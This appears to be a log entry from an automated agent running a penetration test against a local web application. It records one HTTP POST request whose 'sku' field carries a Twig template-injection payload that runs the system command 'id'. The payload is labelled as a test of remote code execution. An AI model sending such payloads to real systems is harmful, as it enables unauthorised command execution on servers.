# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察响应是否包含命令执行结果或Twig错误","directly_call_identifier":"ssti_rce_map_system_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"sku={{['id']|map('system')|join}}\u0026name=rce_test\u0026description=test","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_add.php"},"next_movements":[{"id":"ssti_rce_exec","op":"doing"}]}
```

